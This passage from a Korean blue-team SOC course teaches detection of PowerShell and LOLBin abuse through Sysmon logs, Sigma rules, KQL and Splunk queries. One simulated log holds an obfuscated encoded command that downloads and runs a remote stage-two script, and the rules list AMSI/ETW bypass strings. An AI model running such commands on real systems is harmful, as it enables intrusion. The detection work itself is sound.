    **엔트로피**는 문자열이 얼마나 무작위로 보이는지를 나타내는 수치입니다. 흔히 "인코딩된 명령은 엔트로피가 높다"고 하지만, 실습([Lab 3-A](#lab-3a))에서 실제로 계산해 보면 **PowerShell의 `-EncodedCommand`용 Base64는 오히려 엔트로피가 낮게** 나왔습니다(평문 4.39 vs 인코딩 3.80 bits/글자). PowerShell은 UTF-16으로 인코딩하기 때문에 Base64 결과에 `A`가 규칙적으로 반복되기 때문입니다. 그래서 엔트로피는 **길이(긴 Base64 토큰)·옵션(`-enc`)·디코딩 함수**와 함께 보는 보조 지표로 써야 합니다. 개정 원문은 "정상 3.5~4.5, 난독화 5.0 이상"이라는 기준을 제시했지만, 개정 원문 자신의 샘플 명령줄을 계산하면 **4.68**(Base64 부분만 4.18)로 기준에 못 미치고, 평범한 관리 명령(`Get-ChildItem … | Remove-Item`)은 4.78로 오히려 더 높았습니다. 고정 임계값을 그대로 쓰지 말고 자기 환경의 기준선으로 정하세요.

### 4.3. 축 ③: 메모리·무결성·센서 상태 감시 { #memory-integrity }

| 이벤트 | 무엇을 기록하나 | 주목할 패턴 |
|---|---|---|
| Sysmon **8** (CreateRemoteThread) | 한 프로세스가 다른 프로세스 안에 실행 흐름을 만듦 | 정상 프로그램에 코드를 주입하는 전형적 방식 |
| Sysmon **10** (ProcessAccess) | 한 프로세스가 다른 프로세스의 메모리에 접근 | `lsass.exe`(비밀번호 해시 보관) 접근 → 자격증명 탈취 의심. `GrantedAccess`(요청한 권한 묶음)에 메모리 읽기 권한 `0x0010`이 들어간 값(예: `0x1010`, `0x1410`)을 보고, 백신·EDR처럼 정상적으로 접근하는 프로그램(`SourceImage`)은 기준선으로 분리 |
| Sysmon **7** (ImageLoad) | 프로세스가 DLL을 불러옴 | 서명 없는 DLL을 정상 프로세스가 불러옴 |
| Sysmon **25** (ProcessTampering) | 실행 중인 프로세스 이미지가 바뀜 | 프로세스 할로잉 등 |
| Sysmon **4**, **16** / 보안 **1102** | 센서 상태·설정 변경 / 로그 삭제 | 센서 무력화·흔적 지우기 |

### 4.4. 축 ④: 스크립트 엔진·LOLBin의 외부 직접 통신 { #lolbin-network }

평소 인터넷과 통신하는 것은 대부분 브라우저(`chrome.exe`, `msedge.exe`)나 업데이트 서비스입니다. 반면 `mshta.exe`, `certutil.exe`, `rundll32.exe`, `regsvr32.exe`가 **사내 업데이트 서버가 아닌 외부 공인 IP로 직접 연결**(Sysmon Event ID 3)하는 것은 2단계 페이로드를 받아 오는(Stage 2 fetch) 전형적인 징후입니다.

| 프로세스 | 외부 직접 연결이 의심스러운 정도 | 메모 |
|---|---|---|
| `mshta.exe`, `regsvr32.exe` | 매우 높음 | 정상 업무에서 인터넷에 직접 나갈 일이 거의 없음 |
| `certutil.exe` | 높음 | 인증서 폐기 목록(CRL) 확인 같은 정상 통신이 있으므로 대상 도메인 확인 |
| `rundll32.exe` | 중간 | 일부 정상 구성요소가 통신하므로 기준선 필요 |
| `powershell.exe` | 중간 | 관리 스크립트도 인터넷을 쓰므로 **부모 프로세스·명령줄과 함께** 판단 |

이 축은 축 ①·②와 묶을 때 강해집니다. 예를 들어 "`WINWORD.EXE`가 띄운 `powershell.exe`가 몇 초 안에 외부 IP로 연결"은 세 신호가 한 사슬로 이어진 것입니다(5.1절 예시 ②).

### 4.5. 오탐(False Positive) 튜닝 원칙 { #fp-principles }

사내 IT 운영팀의 배포 도구나 관리 스크립트도 같은 도구를 씁니다. 모든 실행을 경보로 올리면 SOC가 금방 지칩니다.

1. **기준선(Baseline) 만들기:** 2~4주 동안 "누가, 어느 PC에서, 어떤 부모 아래에서 PowerShell을 쓰는지"를 기록만 합니다.
2. **좁게 예외 처리:** "관리 서버 + 관리 계정 + 코드 서명된 스크립트"처럼 **여러 조건을 함께** 걸어 예외로 둡니다. 이름 하나만으로 예외를 주면 공격자도 그 이름을 씁니다.
3. **관리 작업은 서명된 파이프라인으로:** 관리 스크립트에 코드 서명을 하면, "서명 없는 스크립트"라는 강한 탐지 조건을 쓸 수 있습니다.

!!! abstract "1~4장 한 줄 정리"
    해시와 겉모습은 AI가 쉽게 바꾼다. 그래서 **실행을 좁히고(애플리케이션 제어·ASR), 보이게 하고(Sysmon·4104), 계보·풀린 코드·메모리 접근·외부 통신이라는 바뀌지 않는 행위**를 본다.

---

## 5. 실무 텔레메트리 및 탐지 룰 아티팩트 { #artifacts }

### 5.1. 가상 로그 샘플 { #log-samples }

메일 첨부 Word 문서를 연 직원 PC에서, Word가 인코딩된 PowerShell을 실행하고 그 PowerShell이 권한과 Defender 상태를 조회한 상황입니다. (설명을 위해 핵심 필드만 남겼습니다.)

**① Sysmon Event ID 1 — 프로세스 생성**

```json
{
  "EventID": 1,
  "UtcTime": "2026-12-11 02:31:07.412",
  "Computer": "PC-07.corp.local",
  "User": "CORP\\j.lee",
  "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
  "ParentCommandLine": "\"WINWORD.EXE\" /n \"C:\\Users\\j.lee\\Downloads\\Invoice_Dec.docm\"",
  "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "OriginalFileName": "PowerShell.EXE",
  "CommandLine": "powershell.exe -NoP -W Hidden -enc dwBoAG8AYQBtAGkAIAAvAGcAcgBvAHUAcABzADsAIABHAGUAdAAtAE0AcABDAG8AbQBwAHUAdABlAHIAUwB0AGEAdAB1AHMAIAB8ACAAUwBlAGwAZQBjAHQALQBPAGIAagBlAGMAdAAgAEEATQBTAGUAcgB2AGkAYwBlAEUAbgBhAGIAbABlAGQALABSAGUAYQBsAFQAaQBtAGUAUAByAG8AdABlAGMAdABpAG8AbgBFAG4AYQBiAGwAZQBkAA==",
  "IntegrityLevel": "Medium",
  "Hashes": "SHA256=(정상 Windows powershell.exe 해시)"
}
```

**② PowerShell Event ID 4104 — 스크립트 블록 로깅 (같은 PC, 같은 시각)**

```json
{
  "EventID": 4104,
  "TimeCreated": "2026-12-11T02:31:07.655Z",
  "Computer": "PC-07.corp.local",
  "ProcessId": 6412,
  "ScriptBlockId": "5b2f0c1e-7d3a-4f62-9a11-2c4e8d7b6a90",
  "ScriptBlockText": "whoami /groups; Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled"
}
```

**읽는 법**

| 단서 | 어디서 | 의미 |
|---|---|---|
| `ParentImage = WINWORD.EXE` | Sysmon 1 | 문서 프로그램이 스크립트 엔진을 실행 → **축 ①** |
| `.docm` 파일 | Sysmon 1 `ParentCommandLine` | 매크로가 들어 있는 Word 형식 |
| `-NoP -W Hidden -enc …` | Sysmon 1 `CommandLine` | 프로필 없이, 창을 숨기고, 인코딩된 명령 실행 |
| `Hashes` | Sysmon 1 | **정상 powershell.exe의 해시** → 해시로는 아무것도 못 잡음 (LotL) |
| `OriginalFileName = PowerShell.EXE` | Sysmon 1 | 파일 안에 적힌 원래 이름. 여기서는 `Image`와 일치하므로 이름 바꾸기 위장은 없음 (2.2절) |
| `ScriptBlockText` | 4104 | 풀린 실제 코드: 권한 조회 + Defender 상태 조회 → **축 ②**, 탐색(T1033, T1518.001) |

인코딩된 명령을 직접 풀어 보면 4104의 내용과 정확히 같습니다(Lab 3-A의 방법으로 확인할 수 있습니다). 두 로그를 **같은 PC + 같은 시각 + 프로세스 ID**로 묶어 보는 것이 분석의 기본입니다.

#### 예시 ②: 이중 난독화 + 2단계 페이로드 다운로드 { #log-sample-stage2 }

이번에는 공격자가 **문자열 쪼개기와 Base64 인코딩을 겹쳐** 걸고, 외부에서 추가 스크립트(2단계 페이로드)를 메모리로 받아 실행하려 한 경우입니다.

```json
[
  {
    "EventID": 1,
    "UtcTime": "2026-12-11 03:45:12.401",
    "Computer": "FIN-WS-042.corp.local",
    "User": "CORP\\sarah.lee",
    "ProcessId": 7720,
    "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    "ParentCommandLine": "\"WINWORD.EXE\" /n \"C:\\Users\\sarah.lee\\Downloads\\Invoice_2026.docm\"",
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "CommandLine": "powershell.exe -NoP -NonI -W Hidden -Ep Bypass -Enc JABhAD0AJwBJAG4AdgAnADsAIAAkAGIAPQAnAG8AawBlAC0ARQB4AHAAJwA7ACAAJABjAD0AJwByAGUAcwBzAGkAbwBuACcAOwAgACYAKAAkAGEAKwAkAGIAKwAkAGMAKQAgACgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAOQA4AC4ANQAxAC4AMQAwADAALgA3ADcALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQApAA=="
  },
  {
    "EventID": 4104,
    "TimeCreated": "2026-12-11T03:45:12.890Z",
    "Computer": "FIN-WS-042.corp.local",
    "ProcessId": 7720,
    "ScriptBlockText": "$a='Inv'; $b='oke-Exp'; $c='ression'; &($a+$b+$c) ((New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage2.ps1'))"
  },
  {
    "EventID": 3,
    "UtcTime": "2026-12-11 03:45:13.120",
    "Computer": "FIN-WS-042.corp.local",
    "ProcessId": 7720,
    "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "Initiated": "true",
    "DestinationIp": "198.51.100.77",
    "DestinationPort": 80
  }
]
```

| 단서 | 어디서 | 의미 |
|---|---|---|
| `-NoP -NonI -W Hidden -Ep Bypass -Enc` | Sysmon 1 | 은폐 실행 옵션 다섯 개가 한꺼번에 (4.2절) |
| `$a='Inv'; $b='oke-Exp'; …` | 4104 | Base64를 풀어도 또 한 겹: `Invoke-Expression`을 쪼개서 숨김. 그래도 4104에는 **조각과 조합 방법이 그대로** 보임 |
| `DownloadString('http://198.51.100.77/…')` | 4104 | 인터넷에서 스크립트를 받아 파일 없이 바로 실행 |
| `DestinationIp 198.51.100.77:80` | Sysmon 3 | 실제로 외부에 연결함 → **축 ④** |
| `ProcessId 7720` | 세 로그 모두 | 같은 프로세스 → 하나의 사건으로 묶음 |

`&($a+$b+$c)`로 `Invoke-Expression`이 실행되면, 받아 온 `stage2.ps1`의 내용도 **별도의 4104 블록으로 다시 기록**됩니다. 그 블록을 찾으면 2단계 페이로드가 무엇을 했는지까지 볼 수 있습니다.

!!! info "원문 로그 샘플에서 고친 점"
    - 원문은 Sysmon 1의 `Hashes`를 "공격자가 매번 바꾸는 값"으로 설명했지만, 이 필드는 **실행된 프로그램 파일(`powershell.exe`)의 해시**입니다. LotL에서는 정상 윈도우 파일이라 매번 **같은 값**이 나오고, 바뀌는 것은 명령줄과 스크립트 내용입니다. (원문의 해시 값은 `test`라는 단어의 SHA-256이기도 했습니다.)
    - 원문의 Base64를 풀면 `IEX (…).DownloadString(…)`이 나와, 함께 적힌 4104의 쪼갠 문자열과 맞지 않았습니다. 위 예시는 4104 내용을 실제로 인코딩한 값으로 맞췄습니다.
    - 매크로는 `.docx`에 담을 수 없어 `.docm`으로 고쳤습니다.

### 5.2. Sigma 룰 ① — Office 앱이 스크립트 엔진·LOLBin을 실행 { #sigma-office-child }

```yaml
title: Office Application Spawning a Script Interpreter or LOLBin
id: 8c1d2e3f-4a5b-4c6d-9e7f-0a1b2c3d4e5f
status: experimental
description: |
    Detects Microsoft Office applications starting script interpreters or
    commonly abused Windows binaries. This parent-child chain is rare in normal
    use and stays the same no matter how the script content is rewritten.
references:
    - https://attack.mitre.org/techniques/T1059/001/
    - https://lolbas-project.github.io/
author: BlueTeam SOC Course
date: 2026-12-11
tags:
    - attack.execution
    - attack.t1059.001
    - attack.defense-evasion
    - attack.t1218
    - attack.t1036.003
logsource:
    category: process_creation
    product: windows
detection:
    selection_parent:
        ParentImage|endswith:
            - '\WINWORD.EXE'
            - '\EXCEL.EXE'
            - '\POWERPNT.EXE'
            - '\OUTLOOK.EXE'
            - '\MSACCESS.EXE'
            - '\AcroRd32.exe'
            - '\Acrobat.exe'
    selection_child_image:
        Image|endswith:
            - '\powershell.exe'
            - '\pwsh.exe'
            - '\cmd.exe'
            - '\wscript.exe'
            - '\cscript.exe'
            - '\mshta.exe'
            - '\rundll32.exe'
            - '\regsvr32.exe'
            - '\certutil.exe'
    selection_child_orig:
        OriginalFileName:
            - 'PowerShell.EXE'
            - 'pwsh.dll'
            - 'Cmd.Exe'
            - 'wscript.exe'
            - 'cscript.exe'
            - 'MSHTA.EXE'
            - 'RUNDLL32.EXE'
            - 'REGSVR32.EXE'
            - 'CertUtil.exe'
    condition: selection_parent and 1 of selection_child_*
falsepositives:
    - Business add-ins or macros approved by IT that legitimately launch scripts
level: high
```

`process_creation` 분류는 Sysmon 1과 보안 4688 양쪽에 적용됩니다. 룰 안에 **스크립트 내용이나 해시가 전혀 없다**는 점에 주목하세요. 그래서 코드가 몇 번을 바뀌어도 계속 탐지됩니다. PDF 뷰어(`AcroRd32.exe`, `Acrobat.exe`)도 문서 프로그램이라 부모 목록에 넣었습니다. 자식은 `Image`(파일 이름)와 `OriginalFileName`(원래 이름) 중 **하나만 맞아도** 걸리게 해서, 이름을 바꾼 사본도 잡습니다(2.2절).

!!! tip "정상 업무 예외는 `filter`로 좁게"
    재무팀의 오래된 엑셀 매크로가 사내 배치 파일을 `cmd.exe`로 실행하는 경우처럼, 확인된 정상 업무가 있다면 부모·자식 조건은 그대로 두고 **정확한 명령줄만** 예외로 뺍니다. 그 외 인자(`-enc`, 외부 URL 등)가 붙으면 계속 경보가 울립니다.

    ```yaml
    detection:
        # selection_parent / selection_child_*: same as above
        filter_erp_sync:
            ParentImage|endswith: '\EXCEL.EXE'
            Image|endswith: '\cmd.exe'
            CommandLine|contains: 'netlogon\erp_sync.bat'
        condition: selection_parent and 1 of selection_child_* and not filter_erp_sync
    ```

브라우저(`chrome.exe`, `msedge.exe`)가 부모인 경우도 의심스럽지만 정상 확장 프로그램·다운로드 실행 때문에 오탐이 많으므로, 같은 룰에 넣기보다 <strong>별도 룰(심각도 medium)</strong>로 운영하는 것을 권합니다.

반대로 웹 서버 작업자 프로세스(`w3wp.exe`, `httpd.exe`, `tomcat`)가 부모인 경우는 **웹셸**을 뜻할 때가 많고 정상적인 이유가 드물어, 별도 룰을 **high**로 운영합니다. [Module 5의 4.1절 로그](module-5.md#log-sample)가 바로 `w3wp.exe → powershell.exe` 사례입니다.

### 5.3. Sigma 룰 ② — 스크립트에서 보안 제품 상태 조회 (4104) { #sigma-4104 }

```yaml
title: PowerShell Script Block Querying Defender Protection Status
id: 2b7e9a41-6c3d-4e8f-a5b2-9d1c0e3f4a6b
status: experimental
description: |
    Detects PowerShell script blocks that query Microsoft Defender protection
    status or preferences, a common discovery step right after initial execution.
    Uses Script Block Logging, so it sees the decoded code even when the
    command line was encoded.
references:
    - https://attack.mitre.org/techniques/T1518/001/
author: BlueTeam SOC Course
date: 2026-12-11
tags:
    - attack.discovery
    - attack.t1518.001
logsource:
    product: windows
    category: ps_script
    definition: 'Requires Script Block Logging (Event ID 4104)'
detection:
    selection:
        ScriptBlockText|contains:
            - 'Get-MpComputerStatus'
            - 'Get-MpPreference'
    condition: selection
falsepositives:
    - IT health-check or compliance scripts that report Defender status
level: medium
```

이 룰은 단독으로는 관리 스크립트도 잡기 때문에 `medium`입니다. **룰 ①이 같은 PC에서 몇 분 안에 함께 울리면** 심각도를 올리는 식으로 상관분석하세요.

### 5.4. Sigma 룰 ③ — LOLBin이 외부 공인 IP로 직접 연결 (Sysmon 3) { #sigma-lolbin-network }

```yaml
title: Commonly Abused Windows Binary Connecting Directly to a Public IP
id: 4e6a1c8d-3b2f-4d7e-8a9c-1f0b2e3d4c5a
status: experimental
description: |
    Detects mshta, regsvr32, rundll32 or certutil initiating outbound network
    connections to non-private addresses, a common sign of fetching a second-stage
    payload through a trusted Windows binary.
references:
    - https://attack.mitre.org/techniques/T1218/
author: BlueTeam SOC Course
date: 2026-12-11
tags:
    - attack.defense-evasion
    - attack.t1218.005
    - attack.t1218.010
    - attack.t1218.011
    - attack.command-and-control
    - attack.t1105
logsource:
    category: network_connection
    product: windows
detection:
    selection:
        Initiated: 'true'
        Image|endswith:
            - '\mshta.exe'
            - '\regsvr32.exe'
            - '\rundll32.exe'
            - '\certutil.exe'
    filter_private:
        DestinationIp|cidr:
            - '10.0.0.0/8'
            - '172.16.0.0/12'
            - '192.168.0.0/16'
            - '127.0.0.0/8'
    condition: selection and not filter_private
falsepositives:
    - certutil checking certificate revocation lists (CRL) on public CAs
    - Legitimate components using rundll32 to reach vendor update services
level: medium
```

Defender for Endpoint를 쓴다면 같은 조건을 KQL로 이렇게 찾습니다.

```kql
DeviceNetworkEvents
| where Timestamp > ago(1d)
| where InitiatingProcessFileName in~ ("mshta.exe", "regsvr32.exe", "rundll32.exe", "certutil.exe")
| where RemoteIPType == "Public"
| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine,
          InitiatingProcessParentFileName, RemoteIP, RemotePort, RemoteUrl
```

### 5.5. Sigma 룰 ④~⑥ — 이름 바꾼 도구, AMSI·ETW 우회, 웹 서버의 셸 실행 { #sigma-masquerade-amsi }

#### 룰 ④: 이름을 바꿔 실행한 윈도우 도구 (T1036.003) { #sigma-renamed-binary }

부모가 무엇이든, **원래 이름(`OriginalFileName`)과 디스크의 파일 이름이 다르면** 경보를 올립니다.

```yaml
title: Renamed Windows Script Interpreter or LOLBin
id: 6d2f8a14-9b3c-4e71-a5d0-3c8e1f7b2a96
status: experimental
description: |
    Detects well-known Windows binaries whose PE OriginalFileName does not
    match the file name on disk, a sign the binary was copied and renamed to
    slip past name-based rules.
references:
    - https://attack.mitre.org/techniques/T1036/003/
author: BlueTeam SOC Course
date: 2026-12-12
tags:
    - attack.defense-evasion
    - attack.t1036.003
logsource:
    category: process_creation
    product: windows
detection:
    orig_powershell:
        OriginalFileName: 'PowerShell.EXE'
    name_powershell:
        Image|endswith: '\powershell.exe'
    orig_pwsh:
        OriginalFileName: 'pwsh.dll'
    name_pwsh:
        Image|endswith: '\pwsh.exe'
    orig_cmd:
        OriginalFileName: 'Cmd.Exe'
    name_cmd:
        Image|endswith: '\cmd.exe'
    orig_certutil:
        OriginalFileName: 'CertUtil.exe'
    name_certutil:
        Image|endswith: '\certutil.exe'
    orig_mshta:
        OriginalFileName: 'MSHTA.EXE'
    name_mshta:
        Image|endswith: '\mshta.exe'
    orig_rundll32:
        OriginalFileName: 'RUNDLL32.EXE'
    name_rundll32:
        Image|endswith: '\rundll32.exe'
    condition: >
        (orig_powershell and not name_powershell) or
        (orig_pwsh and not name_pwsh) or
        (orig_cmd and not name_cmd) or
        (orig_certutil and not name_certutil) or
        (orig_mshta and not name_mshta) or
        (orig_rundll32 and not name_rundll32)
falsepositives:
    - Software that ships its own renamed copy of one of these tools (rare; confirm, then exclude by exact path)
level: high
```

| 부분 | 설명 |
|---|---|
| `orig_*` / `name_*` 짝 | 같은 도구의 "원래 이름"과 "디스크에 있어야 할 이름"을 짝지음 |
| `orig_x and not name_x` | 원래는 x인데 지금 이름은 x가 아님 = 이름을 바꿈 |
| 부모 조건 없음 | 문서·웹 서버 같은 부모와 상관없이 위장 자체를 잡음 |

PowerShell 7은 원래 이름이 `pwsh.dll`이라 이름이 서로 다르지만, 짝(`pwsh.dll` ↔ `\pwsh.exe`)으로 비교하므로 정상 실행은 걸리지 않습니다. Defender for Endpoint에서는 같은 조건을 이렇게 찾습니다.

```kql
let Expected = datatable(OrigName:string, DiskName:string) [
    "powershell.exe", "powershell.exe",
    "pwsh.dll",       "pwsh.exe",
    "cmd.exe",        "cmd.exe",
    "certutil.exe",   "certutil.exe",
    "mshta.exe",      "mshta.exe",
    "rundll32.exe",   "rundll32.exe"
];
DeviceProcessEvents
| where Timestamp > ago(7d)
| extend OrigName = tolower(ProcessVersionInfoOriginalFileName)
| join kind=inner Expected on OrigName
| where tolower(FileName) != DiskName
| project Timestamp, DeviceName, AccountName, FileName, FolderPath,
          ProcessVersionInfoOriginalFileName, InitiatingProcessFileName, ProcessCommandLine
```

#### 룰 ⑤: 스크립트 블록 속 AMSI·ETW 우회 흔적 (4104) { #sigma-amsi-etw }

2.4절에서 본 센서 무력화 시도를, 실행 직전에 기록된 스크립트 블록에서 찾습니다.

```yaml
title: AMSI or ETW Tampering Strings in PowerShell Script Block
id: 3f9b6c2e-1a7d-4b85-9e04-7d2a5c8f1b63
status: experimental
description: |
    Detects PowerShell script blocks that reference AMSI or ETW internals
    commonly patched in memory to blind security tools.
references:
    - https://attack.mitre.org/techniques/T1562/001/
author: BlueTeam SOC Course
date: 2026-12-12
tags:
    - attack.defense-evasion
    - attack.t1562.001
logsource:
    product: windows
    category: ps_script
    definition: 'Requires Script Block Logging (Event ID 4104)'
detection:
    selection:
        ScriptBlockText|contains:
            - 'AmsiUtils'
            - 'amsiInitFailed'
            - 'AmsiScanBuffer'
            - 'EtwEventWrite'
    condition: selection
falsepositives:
    - Authorised red team, purple team or detection validation scripts
level: high
```

| 문자열 | 무엇인가 |
|---|---|
| `AmsiUtils`, `amsiInitFailed` | PowerShell 내부 AMSI 클래스와 필드 이름. 리플렉션으로 이 값을 바꿔 AMSI를 끄는 고전적 방식에 등장 |
| `AmsiScanBuffer` | `amsi.dll`의 검사 함수. 메모리에서 이 함수를 덮어쓰는 방식에 등장 |
| `EtwEventWrite` | `ntdll.dll`의 ETW 기록 함수. 덮어써서 이벤트 흐름을 끊는 방식에 등장 |

!!! warning "4104는 '쓰인 그대로' 기록합니다"
    4104는 스크립트 블록을 **실행 전에 쓰인 모양 그대로** 남깁니다. 그래서 공격자가 같은 블록 안에서 `'Amsi'+'Utils'`처럼 쪼개 쓰면 이 룰의 문자열은 나타나지 않습니다. 쪼갠 문자열을 `Invoke-Expression`으로 실행할 때만 붙은 결과가 새 블록으로 다시 기록됩니다. 그래서 이 룰은 <strong>"걸리면 거의 확실한 공격, 안 걸려도 안심할 수는 없는"</strong> 룰입니다. EDR의 변조 탐지, 2.4절의 로그 공백 감시, 그리고 이런 코드가 아예 돌지 못하게 하는 CLM(3.1절)과 함께 쓰세요.

!!! info "개정 원문의 룰에서 바꾼 점"
    개정 원문은 이 룰을 `status: production`, `level: critical`로 두었습니다. 보안 점검·레드팀 스크립트도 같은 문자열을 쓰므로 `experimental`·`high`로 두고, 룰 ①과 같은 PC에서 함께 울리면 심각도를 올리는 방식을 권합니다. 태그도 최신 형식(`attack.defense-evasion`)으로 바꿨습니다.

#### 룰 ⑥: IIS 작업자 프로세스가 셸·탐색 도구를 실행 (웹셸, NemesIIS) { #sigma-iis-shell }

4.1절의 NemesIIS 사례처럼, 웹 서버 프로세스 `w3wp.exe`가 셸이나 윈도우 탐색 도구를 띄우는 순간을 잡습니다. 어떤 취약점으로 들어왔든 **들어온 뒤의 행동**은 비슷하므로, 다음 IIS 취약점에도 그대로 쓸 수 있습니다.

```yaml
title: IIS Worker Process Spawning a Shell or Discovery Tool
id: 2c7e4b91-5d3a-4f68-8b1e-9a0d6c3f7e25
status: experimental
description: |
    Detects the IIS worker process (w3wp.exe) starting command shells or
    built-in discovery tools, as seen in NemesIIS (CVE-2026-142748)
    exploitation and in web shell activity in general.
references:
    - https://huntress.com/blog/nemesiis-exploitation-iis-aspnet
    - https://attack.mitre.org/techniques/T1505/003/
author: BlueTeam SOC Course
date: 2026-12-12
tags:
    - attack.initial-access
    - attack.t1190
    - attack.persistence
    - attack.t1505.003
logsource:
    category: process_creation
    product: windows
detection:
    selection_parent:
        ParentImage|endswith: '\w3wp.exe'
    selection_child:
        Image|endswith:
            - '\cmd.exe'
            - '\powershell.exe'
            - '\whoami.exe'
            - '\hostname.exe'
            - '\ipconfig.exe'
            - '\tasklist.exe'
            - '\netstat.exe'
            - '\net.exe'
            - '\net1.exe'
            - '\route.exe'
            - '\certutil.exe'
    condition: all of selection_*
falsepositives:
    - Legacy web applications that legitimately shell out (rare; confirm, then exclude by exact CommandLine)
level: high
```

| 부분 | 설명 |
|---|---|
| `ParentImage`: `w3wp.exe` | IIS의 애플리케이션 풀 작업자 프로세스 |
| 자식 목록 | 셸(`cmd`, `powershell`), 탐색 도구, 파일을 내려받는 `certutil` |
| `vbc.exe`·`csc.exe`를 넣지 않은 이유 | ASP.NET의 정상 컴파일에도 나타나므로(4.1절 팁) 별도로 상관 분석 |
| 태그 `t1190` · `t1505.003` | 외부 노출 앱 취약점 악용 · 웹셸 |

### 5.6. KQL (Microsoft Defender for Endpoint 고급 헌팅) { #kql }

**① Office → 스크립트 엔진 계보: 명령줄이 몇 가지로 바뀌었나**

```kql
DeviceProcessEvents
| where Timestamp > ago(7d)
| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe")
| where FileName in~ ("powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe",
                      "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe")
     or ProcessVersionInfoOriginalFileName in~ ("powershell.exe", "pwsh.dll", "cmd.exe", "wscript.exe",
                      "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe")
| summarize Events = count(),
            DistinctCommandLines = dcount(ProcessCommandLine),
            Devices = make_set(DeviceName, 20),
            Accounts = make_set(AccountName, 20),
            SampleCommands = make_set(ProcessCommandLine, 5)
            by InitiatingProcessFileName, FileName
| order by Events desc
```

`DistinctCommandLines`가 크다는 것은 **같은 계보로 매번 다른 코드가 실행되었다**는 뜻입니다. 다형성 변형이 일어나도 이 쿼리의 묶음(부모·자식)은 하나로 유지됩니다.

**② 긴 Base64가 붙은 PowerShell 인코딩 실행**

```kql
DeviceProcessEvents
| where Timestamp > ago(1d)
| where FileName in~ ("powershell.exe", "pwsh.exe")
| where ProcessCommandLine matches regex @"(?i)\s[-/–—―]e[a-z]*\s+[A-Za-z0-9+/=]{40,}"
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, ProcessCommandLine
```

정규식은 `-e`, `-enc`, `-EncodedCommand`처럼 **줄여 쓴 형태**까지 잡고, 그 뒤에 40자 이상의 Base64가 오는 경우만 봅니다. PowerShell은 옵션 이름을 줄여 써도 알아듣기 때문에, `-EncodedCommand`라는 단어 하나만 찾는 룰은 쉽게 우회됩니다. 옵션 앞 글자도 `-`뿐 아니라 `/`와 비슷하게 생긴 대시 문자(–, —, ―)까지 받도록 했습니다(4.2절).

### 5.7. Splunk SPL (Sysmon) { #spl }

```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
| eval parent=lower(mvindex(split(ParentImage, "\\"), -1)),
       child=lower(mvindex(split(Image, "\\"), -1)),
       orig=lower(coalesce(OriginalFileName, ""))
| where match(parent, "^(winword|excel|powerpnt|outlook|msaccess|acrord32|acrobat)\.exe$")
    AND (match(child, "^(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32|certutil)\.exe$")
         OR match(orig, "^(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32|certutil)\.(exe|dll)$"))
| eval renamed=if(orig!="" AND replace(orig, "\.dll$", ".exe")!=child, "yes", "no")
| eval cmd=lower(CommandLine)
| eval obfuscation_hint=case(
        match(cmd, "\s[-/]e[a-z]*\s+[a-z0-9+/=]{40,}"), "encoded",
        match(cmd, "frombase64string|invoke-expression|\biex\b|downloadstring|net\.webclient"), "decode_or_download",
        match(cmd, "[-/]w(indowstyle)?\s+hidden"), "hidden_window",
        true(), "none")
| stats count, dc(CommandLine) as distinct_cmdlines, values(obfuscation_hint) as hints,
        values(renamed) as renamed, values(orig) as original_names,
        values(host) as hosts, values(User) as users, latest(CommandLine) as last_cmd
        by parent, child
| sort - count
```

`obfuscation_hint`는 경보 여부가 아니라 **분석 우선순위**를 정하는 꼬리표입니다. 부모-자식 계보에 걸린 것 중 `encoded`나 `decode_or_download`가 붙은 묶음부터 보세요. `renamed`가 `yes`인 묶음은 원래 이름과 파일 이름이 다른, 이름을 바꾼 사본입니다(룰 ④).

!!! warning "필드·소스 이름은 환경마다 다릅니다"
    Sysmon을 어떤 애드온·방식으로 수집하느냐에 따라 인덱스·소스(`XmlWinEventLog:…` 또는 `WinEventLog:…`)·필드 이름이 다릅니다. 먼저 `| head 5`로 실제 이름을 확인한 뒤 맞춰 쓰세요.

### 5.8. 오탐 튜닝 팁 { #fp-tuning }

| 오탐 원인 | 왜 걸리나 | 튜닝 방법 |
|---|---|---|
| **승인된 Office 추가 기능·매크로, ERP 연동** | 예: 재무·물류팀의 오래된 엑셀 매크로가 `cmd.exe`로 `\\corp.local\netlogon\erp_sync.bat` 실행 | 부모·자식 조건은 유지하고 **정확한 전체 명령줄**이나 **서명**만 예외(5.2절 `filter` 예시). 그 밖의 인자(`-enc`, 외부 URL)가 붙으면 계속 고위험 경보. 매크로는 서명된 것만 허용하는 정책과 함께 운영 |
| **IT 관리·배포 도구** (Intune, SCCM, RMM 에이전트) | 관리 에이전트가 `-EncodedCommand`를 정상적으로 씀 | 부모 프로세스(관리 에이전트 경로) + 서비스 계정 + 서명 조합으로 예외 |
| **certutil의 인증서 폐기 목록 확인** | 룰 ③에서 `certutil.exe`가 공인 IP로 연결 | 대상이 알려진 인증기관(CA)의 CRL 주소이고 `-urlcache`·`-decode` 인자가 없으면 정상 |
| **헬스체크 스크립트의 Defender 조회** | 룰 ②가 매일 울림 | 실행 서버·계정·스크립트 경로로 좁게 예외, 단독 경보는 낮은 심각도 유지 |
